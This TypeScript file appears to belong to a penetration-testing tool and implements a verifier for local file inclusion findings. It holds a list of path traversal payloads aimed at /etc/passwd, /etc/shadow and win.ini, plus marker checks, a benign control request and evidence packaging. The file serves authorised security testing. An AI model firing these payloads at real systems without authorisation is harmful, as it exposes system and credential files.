import type { BrowserEngine } from "../engine"
import type { VerificationScenario, VerifierResult, EvidencePackage } from "../types"
import { Confidence, ProofStatus } from "../../shared/types"
import type { EvidenceCollector } from "../../evidence/collector"
import { packageProvenance, resolveTargetUrl } from "../../evidence/custody"
import { randomUUID, createHash } from "crypto"
import { tmpdir } from "os"
import { join } from "path"
import { existsSync, mkdirSync, rmSync, readdirSync } from "fs"

/**
 * LFI Verifier — attempts to read sensitive files through path traversal
 * and confirms the content contains expected markers.
 *
 * Strategy:
 * 1. Probe the LFI-prone endpoint with common path traversal payloads
 * 2. Check the response for expected file contents (e.g., /etc/passwd markers)
 * 3. Confirm the file content was actually returned (not just reflected)
 */
export class LFIVerifier implements VerificationScenario {
  name = "lfi"
  description = "Local File Inclusion — confirms LFI by reading /etc/passwd through path traversal"

  private logs: string[] = []
  private lfiConfirmed = false
  private fileContentDetected = false
  private fileContentWith200Detected = false
  private capturedScreenshots: { data: Buffer; label: string }[] = []
  private capturedResponses: string[] = []
  private capturedRequests: string[] = []
  private harDir: string | null = null
  private videoDir: string | null = null
  private probeEndpoint = ""
  private probeResults: { payload: string; status: number; bodyPreview: string; markers: string[] }[] = []
  private controlRequest = ""
  private controlMarkers: string[] = []
  private controlCompleted = false
  private controlLeaked = false

  // Path traversal payloads targeting /etc/passwd
  private static readonly LFI_PAYLOADS = [
    "../../etc/passwd",
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\..\\windows\\win.ini",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
    "..%252f..%252f..%252fetc/passwd",
    "/etc/passwd",
    "file:///etc/passwd",
    "../../etc/shadow",
    "../../../etc/shadow",
    "../../../../etc/shadow",
  ]

  // Markers that indicate the target file content was returned
  private static readonly LFI_SUCCESS_MARKERS = [
    "root:",
    "nobody:",
    "daemon:",
    "bin:",
    "/bin/bash",
    "/bin/sh",
    "/usr/sbin/nologin",
    "[extensions]",
    "[fonts]",
  ]

  constructor(
    private engine: BrowserEngine,
    private targetUrl: string,
    private lfiParameter: string,  // The URL parameter vulnerable to LFI (e.g., "file", "page", "include")
    private collector?: EvidenceCollector,
    private engagementId?: string,
    private findingId?: string,
  ) {}

  async setup(): Promise<void> {
    // Normalize the base endpoint
    this.probeEndpoint = this.lfiParameter.startsWith("http")
      ? this.lfiParameter
      : this.lfiParameter.includes("=")
        ? `${this.targetUrl.replace(/\/+$/, "")}/${this.lfiParameter.startsWith("/") ? this.lfiParameter.slice(1) : this.lfiParameter}`
        : `${this.targetUrl.replace(/\/+$/, "")}?${this.lfiParameter}=`

    await this.engine.launch()
    this.harDir = join(tmpdir(), `argus-har-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`)
    mkdirSync(this.harDir, { recursive: true })
    this.videoDir = join(tmpdir(), `argus-video-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`)
    mkdirSync(this.videoDir, { recursive: true })
    this.logs.push(`LFI verifier setup complete — probing endpoint: ${this.probeEndpoint}`)
  }

  async cleanup(): Promise<void> {
    await this.engine.close()
    if (this.videoDir && existsSync(this.videoDir)) {
      try { rmSync(this.videoDir, { recursive: true, force: true }) } catch { /* best-effort cleanup */ }
    }
    if (this.harDir && existsSync(this.harDir)) {
      try { rmSync(this.harDir, { recursive: true, force: true }) } catch { /* best-effort */ }
    }
  }

  async execute(): Promise<void> {
    const context = await this.engine.createContext({ harDir: this.harDir ?? undefined, captureHar: this.collector?.capturesHar ?? false, videoDir: this.videoDir ?? undefined, captureVideo: this.collector?.capturesVideo ?? false })

    for (const payload of LFIVerifier.LFI_PAYLOADS) {
      const probeUrl = this.probeEndpoint.includes("=")
        ? this.probeEndpoint + payload
        : `${this.probeEndpoint}${payload}`

      try {
        // The response from page.goto is captured by using context.newPage + page.goto directly
        const page = await context.newPage()
        const response = await page.goto(probeUrl, { waitUntil: "networkidle", timeout: 30000 }).catch(() => null)
        const pageStatus = response?.status() ?? 0
        await page.waitForLoadState("networkidle", { timeout: 10000 }).catch(() => {})
        const bodyText = await page.textContent("body").catch(() => "")
        const bodyLower = (bodyText ?? "").toLowerCase()

        this.capturedRequests.push(`GET ${probeUrl}`)

        // Check for LFI success markers in response
        const matchedMarkers = LFIVerifier.LFI_SUCCESS_MARKERS.filter(m => bodyLower.includes(m.toLowerCase()))

        this.capturedResponses.push(`LFI probe "${payload}": HTTP ${pageStatus}, ${matchedMarkers.length} marker(s)`)

        this.probeResults.push({
          payload,
          status: pageStatus,
          bodyPreview: (bodyText ?? "").slice(0, 500),
          markers: matchedMarkers,
        })

        if (matchedMarkers.length > 0) {
          this.fileContentDetected = true
          if (pageStatus === 200) {
            // Confirmed LFI: file content returned with success status
            this.fileContentWith200Detected = true
            this.logs.push(`LFI confirmed with payload "${payload}": HTTP 200, markers=${matchedMarkers.join(", ")}`)
          } else {
            // Suspicious: markers found but non-200 status (possibly reflected in error page)
            this.logs.push(`LFI suspicious with payload "${payload}": HTTP ${pageStatus} (non-200), markers=${matchedMarkers.join(", ")} — may be error page reflection`)
          }
        }

        try {
          const shot = await this.engine.captureScreenshot(page)
          this.capturedScreenshots.push({ data: shot, label: `lfi-${payload.replace(/[^a-zA-Z0-9]/g, "-").slice(0, 30)}` })
        } catch { /* best-effort */ }

        await page.close()
      } catch {
        this.logs.push(`LFI probe failed: ${payload}`)
        this.probeResults.push({ payload, status: 0, bodyPreview: "", markers: [] })
      }
    }

    // Negative control: the same parameter with a benign filename. A marker
    // that appears here too is page decoration, not a file read. Without a
    // completed control the check is inconclusive, never a clean negative.
    if (this.probeEndpoint) {
      const controlUrl = `${this.probeEndpoint}index.html`
      try {
        const page = await context.newPage()
        const response = await page.goto(controlUrl, { waitUntil: "networkidle", timeout: 30000 }).catch(() => null)
        const pageStatus = response?.status() ?? 0
        await page.waitForLoadState("networkidle", { timeout: 10000 }).catch(() => {})
        const bodyText = await page.textContent("body").catch(() => "")
        const bodyLower = (bodyText ?? "").toLowerCase()
        this.controlRequest = controlUrl
        this.controlCompleted = pageStatus > 0
        this.controlMarkers = LFIVerifier.LFI_SUCCESS_MARKERS.filter(m => bodyLower.includes(m.toLowerCase()))
        this.controlLeaked = this.controlMarkers.length > 0
        this.capturedRequests.push(`GET ${controlUrl}`)
        this.capturedResponses.push(`LFI control: HTTP ${pageStatus}, ${this.controlMarkers.length} marker(s)`)
        await page.close()
      } catch {
        this.logs.push(`LFI control failed: ${controlUrl}`)
      }
    }

    this.lfiConfirmed = this.fileContentWith200Detected && this.controlCompleted && !this.controlLeaked
    if (this.fileContentWith200Detected && this.controlLeaked) {
      this.logs.push("LFI inconclusive: the benign control also returned file markers")
    }
    this.logs.push(`LFI ${this.lfiConfirmed ? "CONFIRMED" : "not detected"}`)
  }

  async verify(): Promise<VerifierResult> {
    const passed = this.lfiConfirmed
    const proofStatus = passed
      ? ProofStatus.REPRODUCED
      : !this.controlCompleted || this.controlLeaked
        ? ProofStatus.INCONCLUSIVE
        : ProofStatus.NOT_REPRODUCED
    const controls = this.controlCompleted
      ? [{
          kind: "harmless-control-value",
          description: "the same parameter with a benign filename",
          reference: this.controlRequest,
          outcome: this.controlLeaked
            ? "the benign control also returned file markers"
            : "no file markers in the benign control",
        }]
      : []

    const summary = passed
      ? this.fileContentDetected
        ? `LFI confirmed: ${this.getSuccessfulProbes()} payload(s) returned file contents (e.g., /etc/passwd markers found)`
        : `LFI confirmed: ${this.getSuccessfulProbes()} payload(s) triggered path traversal`
      : proofStatus === ProofStatus.INCONCLUSIVE
        ? this.controlLeaked
          ? "LFI inconclusive: the benign control also returned file markers, so the differential is not causal"
          : "LFI inconclusive: no control request completed, so absence was not established"
        : `LFI not detected: No path traversal payload returned file contents`

    return {
      passed,
      proofStatus,
      controls,
      // HIGH confidence: markers found with HTTP 200 (actual file read)
      // MEDIUM confidence: markers found but all non-200 status (possible error page reflection)
      confidence: passed && this.fileContentWith200Detected ? Confidence.HIGH
        : passed ? Confidence.MEDIUM
        : Confidence.INFORMATIONAL,
      confidenceScore: this.computeConfidence(passed),
      evidence: [],
      identity: [{ role: "anonymous", context: "unauthenticated browser session" }],
      summary,
    }
  }

  /**
   * Compute graded confidence score (0.0-1.0) from signal strength.
   * File content with HTTP 200 = very high confidence (actual file read).
   * File content with non-200 = medium confidence (possible error reflection).
   */
  private computeConfidence(passed: boolean): number {
    if (!passed) return 0.0
    if (this.fileContentWith200Detected) return 0.9
    if (this.fileContentDetected) return 0.5
    return 0.3
  }

  async collectEvidence(confidence: Confidence = Confidence.INFORMATIONAL): Promise<EvidencePackage> {
    const collectedArtifacts: import("../../evidence/types").ArtifactEntry[] = []
    let computedHash = ""
    let manifest: import("../../evidence/types").EvidenceManifest | null = null
    // Who collected this package, in which phase, against which endpoint, for
    // which finding — the chain-of-custody record travels with the evidence.
    const custody = {
      source_tool: this.name,
      phase: "verify",
      target_url: resolveTargetUrl(this.targetUrl, this.lfiParameter),
      parent_finding_id: this.findingId,
    }
    // The threshold governs how much is *stored*, never whether the package is
    // authenticated: signing and provenance are unconditional.
    const capture = typeof this.collector?.shouldCapture !== "function" || this.collector.shouldCapture(confidence)
    if (this.collector && this.engagementId && this.findingId && capture) {
      for (const shot of this.capturedScreenshots) {
        const entry = await this.collector.captureScreenshot(this.engagementId, this.findingId, shot.data).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      for (const req of this.capturedRequests) {
        const entry = await this.collector.saveRequest(this.engagementId, this.findingId, req).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      for (const res of this.capturedResponses) {
        const entry = await this.collector.saveResponse(this.engagementId, this.findingId, res).catch(() => null)
        if (entry) collectedArtifacts.push(entry)
      }
      if (this.harDir) {
        const harArtifacts = await this.collector.ingestHarFiles(this.engagementId, this.findingId, this.harDir).catch(() => [])
        collectedArtifacts.push(...harArtifacts)
      }
      if (this.videoDir && existsSync(this.videoDir)) {
        const videoFiles = readdirSync(this.videoDir).filter((file) => file.endsWith(".webm")).sort()
        for (const videoFile of videoFiles) {
          const entry = await this.collector.saveVideo(this.engagementId, this.findingId, join(this.videoDir, videoFile)).catch(() => null)
          if (entry) collectedArtifacts.push(entry)
        }
      }

    }

    if (this.collector && this.engagementId && this.findingId) {
      manifest = await this.collector.createPackage(this.engagementId, this.findingId, collectedArtifacts, custody).catch(() => null)
      if (manifest) computedHash = manifest.package_hash
    }

    if (!computedHash && collectedArtifacts.length > 0) {
      const hashInput = collectedArtifacts.map((a) => a.hash || a.path).join("")
      computedHash = createHash("sha256").update(hashInput).digest("hex")
    }

    return {
      packageId: randomUUID(),
      findingId: this.findingId ?? "",
      artifacts: collectedArtifacts.length > 0
        ? collectedArtifacts.map((a) => ({ path: a.path, type: a.type, hash: a.hash }))
        : [
            ...this.capturedScreenshots.map((s) => ({ path: `lfi-${s.label}.png`, type: "screenshot" as const })),
            ...this.capturedRequests.map((r) => ({ path: r, type: "request" as const })),
            ...this.capturedResponses.map((r) => ({ path: r, type: "response" as const })),
          ],
      packageHash: computedHash,
      createdAt: new Date().toISOString(),
      ...packageProvenance(manifest, custody),
    }
  }

  private getSuccessfulProbes(): number {
    return this.probeResults.filter(r => r.markers.length > 0).length
  }
}
